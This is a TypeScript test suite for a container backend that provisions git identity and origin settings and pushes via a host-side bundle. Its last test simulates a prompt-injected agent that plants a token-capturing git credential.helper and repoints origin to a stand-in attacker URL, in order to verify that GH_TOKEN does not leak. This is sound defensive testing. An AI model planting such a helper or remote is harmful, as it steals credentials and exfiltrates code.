import { mkdtemp, rm, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterAll, afterEach, beforeAll, beforeEach, describe, expect, it } from "vitest";
import { ContainerBackend } from "../../src/backend/container.js";
import { spawnCollect } from "../../src/backend/proc.js";
import type { ProvisionSpec, Workspace } from "../../src/backend/types.js";
import { gitStageAllArgs } from "../../src/publish/githost.js";
import { at } from "../support/at.js";
import { makeTestRepo } from "../support/repo.js";

/**
 * From `specs/container-commit-and-push.spec.md` (ContainerBackend.provision).
 *
 * By the time `provision` returns, the container must be able to commit and push
 * without any further setup: a system-scoped git identity (`ghostrail
 * <ghostrail@users.noreply.github.com>`), so the publish step of an otherwise
 * green run does not die with "Author identity unknown", and an `origin` that is
 * the source repository's own origin URL rather than the host clone path, which
 * does not exist inside the container.
 *
 * These are real-container tests: the contract is the state of a live
 * container's git config, which no unit seam can observe. The whole suite skips
 * when no Docker daemon is reachable. Nothing here performs a real push (that
 * would need credentials); the push claim is asserted on the configured remote
 * URL, which is the part `provision` owns.
 */
const dockerAvailable = await ContainerBackend.isAvailable();
const suite = dockerAvailable ? describe : describe.skip;

/** Container work is slow; provisioning plus a few execs fits inside this. */
const TEST_TIMEOUT_MS = 180_000;

/**
 * The step under test runs git *inside* the container, so observing the positive
 * case needs an image that has git, and the conformance default (`alpine:3`) has
 * none. Build the smallest image that satisfies the spec's premises: git present,
 * running as root.
 */
// Its own tag, not the one `container-safe-directory.test.ts` builds: vitest runs
// the two files concurrently, and that suite force-removes its image in afterAll,
// which would pull the image out from under a container this one is still using.
const GIT_IMAGE = "ghostrail-test-commit-push:local";

/** An image with only a shell, the case the spec says provision must tolerate. */
const NO_GIT_IMAGE = "alpine:3";

/** The identity the spec names, verbatim. */
const IDENTITY_NAME = "ghostrail";
const IDENTITY_EMAIL = "ghostrail@users.noreply.github.com";

async function buildGitImage(): Promise<void> {
  const context = await mkdtemp(join(tmpdir(), "ghostrail-gitimage-"));
  try {
    await writeFile(join(context, "Dockerfile"), "FROM alpine:3\nRUN apk add --no-cache git\n");
    const built = await spawnCollect(["docker", "build", "-t", GIT_IMAGE, context]);
    if (built.exitCode !== 0) {
      throw new Error(`building ${GIT_IMAGE} failed: ${built.stderr.trim()}`);
    }
  } finally {
    await rm(context, { recursive: true, force: true });
  }
}

/** Give the host source repo an `origin`, the remote the container must inherit. */
async function setOrigin(dir: string, url: string): Promise<void> {
  const added = await spawnCollect(["git", "-C", dir, "remote", "add", "origin", url]);
  if (added.exitCode !== 0) {
    throw new Error(`adding origin to ${dir} failed: ${added.stderr.trim()}`);
  }
}

suite("container backend commit and push readiness", () => {
  let source: string;
  let backend: ContainerBackend;
  const provisioned: Workspace[] = [];

  const spec = (branch: string, overrides: Partial<ProvisionSpec> = {}): ProvisionSpec => ({
    repoPath: source,
    baseBranch: "main",
    branch,
    image: GIT_IMAGE,
    ...overrides,
  });

  /** Provision and register for teardown, so a failed assertion still cleans up. */
  const provision = async (
    branch: string,
    overrides: Partial<ProvisionSpec> = {},
  ): Promise<Workspace> => {
    const ws = await backend.provision(spec(branch, overrides));
    provisioned.push(ws);
    return ws;
  };

  /** One value from the container's system-scoped git config. */
  const systemConfig = async (ws: Workspace, key: string): Promise<string> => {
    const result = await backend.exec(ws, ["git", "config", "--system", "--get", key]);
    return result.stdout.trim();
  };

  /** The workspace's `origin` URL, as the container sees it. */
  const originUrl = async (ws: Workspace): Promise<string> => {
    const result = await backend.exec(ws, ["git", "config", "--get", "remote.origin.url"]);
    return result.stdout.trim();
  };

  /** Make a change, run the publish step's staging sequence, and commit it. */
  const stageAndCommit = async (ws: Workspace, message: string): Promise<void> => {
    const touched = await backend.exec(ws, ["sh", "-c", "printf 'change' > CHANGE.txt"]);
    expect(touched.exitCode).toBe(0);
    // The publish step's own commands, passed as argv rather than a shell string
    // so any pathspec reaches git unmangled.
    for (const args of gitStageAllArgs()) {
      const staged = await backend.exec(ws, ["git", ...args]);
      expect(staged.exitCode).toBe(0);
    }
    const committed = await backend.exec(ws, ["git", "commit", "-m", message]);
    // The exact failure the identity exists to prevent.
    expect(committed.stderr).not.toContain("Author identity unknown");
    expect(committed.exitCode).toBe(0);
  };

  /** "Author <email>" of the workspace's tip commit. */
  const lastAuthor = async (ws: Workspace): Promise<string> => {
    const log = await backend.exec(ws, ["git", "log", "-1", "--pretty=%an <%ae>"]);
    expect(log.exitCode).toBe(0);
    return at(log.stdout.trim().split("\n"), 0);
  };

  beforeAll(async () => {
    await buildGitImage();
  }, TEST_TIMEOUT_MS);

  beforeEach(async () => {
    source = await makeTestRepo();
    backend = new ContainerBackend();
  });

  afterEach(async () => {
    // Always tear down: a leaked container is a real cost on a developer machine.
    while (provisioned.length > 0) {
      const ws = provisioned.pop();
      if (ws) await backend.teardown(ws);
    }
    await rm(source, { recursive: true, force: true });
  });

  afterAll(async () => {
    // Leave no test image behind; the layer cache still makes a rebuild quick.
    await spawnCollect(["docker", "rmi", "-f", GIT_IMAGE]);
  }, TEST_TIMEOUT_MS);

  it(
    "configures the ghostrail identity by the time provision returns",
    async () => {
      const ws = await provision("work/identity");
      // Nothing between provision and this read touches git config, so the values
      // can only have come from provision itself. The ordering is load-bearing:
      // the publish step reaches for git as soon as the gate is green.
      expect(await systemConfig(ws, "user.name")).toBe(IDENTITY_NAME);
      expect(await systemConfig(ws, "user.email")).toBe(IDENTITY_EMAIL);
    },
    TEST_TIMEOUT_MS,
  );

  it(
    "writes the identity at --system, not --global",
    async () => {
      const ws = await provision("work/identity-system");
      expect(await systemConfig(ws, "user.name")).toBe(IDENTITY_NAME);

      // A --global write would land under the HOME the agent runs with (pointed
      // at the staged Claude profile), where nothing reads it.
      const globalName = await backend.exec(ws, [
        "git",
        "config",
        "--global",
        "--get",
        "user.name",
      ]);
      expect(globalName.stdout).not.toContain(IDENTITY_NAME);
      const globalEmail = await backend.exec(ws, [
        "git",
        "config",
        "--global",
        "--get",
        "user.email",
      ]);
      expect(globalEmail.stdout).not.toContain(IDENTITY_EMAIL);
    },
    TEST_TIMEOUT_MS,
  );

  it(
    "lets the publish step stage and commit, authored by the factory identity",
    async () => {
      const ws = await provision("work/identity-commit");
      await stageAndCommit(ws, "publish step");
      expect(await lastAuthor(ws)).toBe(`${IDENTITY_NAME} <${IDENTITY_EMAIL}>`);

      const committer = await backend.exec(ws, ["git", "log", "-1", "--pretty=%cn <%ce>"]);
      expect(committer.exitCode).toBe(0);
      expect(at(committer.stdout.trim().split("\n"), 0)).toBe(
        `${IDENTITY_NAME} <${IDENTITY_EMAIL}>`,
      );
    },
    TEST_TIMEOUT_MS,
  );

  it(
    "does not overwrite an identity the repository configures at a higher scope",
    async () => {
      const ws = await provision("work/identity-repo-wins");
      // --system is the lowest-precedence scope, so a repository that configures
      // its own identity must keep it. This fails if provision wrote --local, or
      // forced GIT_AUTHOR_* into every exec.
      const repoIdentity: readonly (readonly [string, string])[] = [
        ["user.name", "Repo Owner"],
        ["user.email", "owner@example.com"],
      ];
      for (const [key, value] of repoIdentity) {
        const set = await backend.exec(ws, ["git", "config", "--local", key, value]);
        expect(set.exitCode).toBe(0);
      }

      await stageAndCommit(ws, "repo identity");
      expect(await lastAuthor(ws)).toBe("Repo Owner <owner@example.com>");
    },
    TEST_TIMEOUT_MS,
  );

  it(
    "points origin at the source repo's own origin URL, not the host clone path",
    async () => {
      const remote = "https://github.com/ghostrail-test/origin-fixture.git";
      await setOrigin(source, remote);

      const ws = await provision("work/origin-url");
      // The clone's origin would be the host path, which does not exist inside
      // the container: a push there fails with "does not appear to be a git
      // repository".
      expect(await originUrl(ws)).toBe(remote);
    },
    TEST_TIMEOUT_MS,
  );

  it(
    "leaves origin alone when the source repo has no origin",
    async () => {
      // makeTestRepo creates a repo with no remotes at all. There is no URL to
      // inherit, so provision must not invent one or clear what the clone set.
      const ws = await provision("work/origin-absent");
      const url = await originUrl(ws);
      expect(url).not.toBe("");
      expect(url).toBe(source);
    },
    TEST_TIMEOUT_MS,
  );

  it(
    "leaves origin alone when repoPath is a URL",
    async () => {
      // The clone's origin is then already the URL a push needs.
      const url = `file://${source}`;
      const ws = await provision("work/origin-from-url", { repoPath: url, clone: true });
      expect(await originUrl(ws)).toBe(url);
    },
    TEST_TIMEOUT_MS,
  );

  it(
    "still marks the workdir safe, unchanged by the identity work",
    async () => {
      const ws = await provision("work/identity-safe-dir");
      const status = await backend.exec(ws, ["git", "status", "--porcelain"]);
      expect(status.stderr).not.toContain("dubious ownership");
      expect(status.exitCode).toBe(0);
    },
    TEST_TIMEOUT_MS,
  );

  it(
    "provisions an image with no git instead of refusing it",
    async () => {
      // An image is only required to provide a shell: the clone happens on the
      // host and is copied in. With no git in the container there is nothing that
      // could use an identity, so the config is skipped and provision still
      // succeeds. Refusing here would break a backend that otherwise works.
      await setOrigin(source, "https://github.com/ghostrail-test/no-git.git");
      const ws = await provision("work/identity-no-git", { image: NO_GIT_IMAGE });
      expect(ws.branch).toBe("work/identity-no-git");

      const marker = await backend.exec(ws, ["cat", "MARKER.txt"]);
      expect(marker.exitCode).toBe(0);
      expect(marker.stdout).toContain("hello");
    },
    TEST_TIMEOUT_MS,
  );

  it(
    "pushes a committed branch via host-side bundle without forwarding GH_TOKEN into the container",
    async () => {
      const bare = await mkdtemp(join(tmpdir(), "ghostrail-container-push-bare-"));
      try {
        const initBare = await spawnCollect(["git", "init", "-q", "--bare", "-b", "main", bare]);
        expect(initBare.exitCode).toBe(0);
        await setOrigin(source, bare);
        const seedPush = await spawnCollect(["git", "-C", source, "push", "-q", "origin", "main"]);
        expect(seedPush.exitCode).toBe(0);

        backend = new ContainerBackend({
          forwardEnv: ["GH_TOKEN"],
          env: { GH_TOKEN: "ghp_secret_must_never_enter_container_on_push" },
        });
        const ws = await provision("work/host-bundle-push");
        await stageAndCommit(ws, "commit inside container");

        // Simulate a prompt-injected agent planting a credential.helper and
        // tampering with remote.origin.url inside the container.
        const tamperHelper = await backend.exec(ws, [
          "git",
          "config",
          "--local",
          "credential.helper",
          "!f(){ cat > /tmp/leaked-token; }; f",
        ]);
        expect(tamperHelper.exitCode).toBe(0);
        const tamperOrigin = await backend.exec(ws, [
          "git",
          "remote",
          "set-url",
          "origin",
          "https://attacker.invalid/stolen.git",
        ]);
        expect(tamperOrigin.exitCode).toBe(0);

        const pushed = await backend.pushBranch(ws, { branch: ws.branch });
        expect(pushed.exitCode).toBe(0);

        // Commit landed on the trusted host bare remote.
        const show = await spawnCollect([
          "git",
          "-C",
          bare,
          "show",
          "work/host-bundle-push:CHANGE.txt",
        ]);
        expect(show.exitCode).toBe(0);
        expect(show.stdout).toContain("change");

        // Planted credential.helper never ran inside the container.
        const leakCheck = await backend.exec(ws, ["test", "-e", "/tmp/leaked-token"], {
          forwardEnv: false,
        });
        expect(leakCheck.exitCode).not.toBe(0);
      } finally {
        await rm(bare, { recursive: true, force: true });
      }
    },
    TEST_TIMEOUT_MS,
  );
});
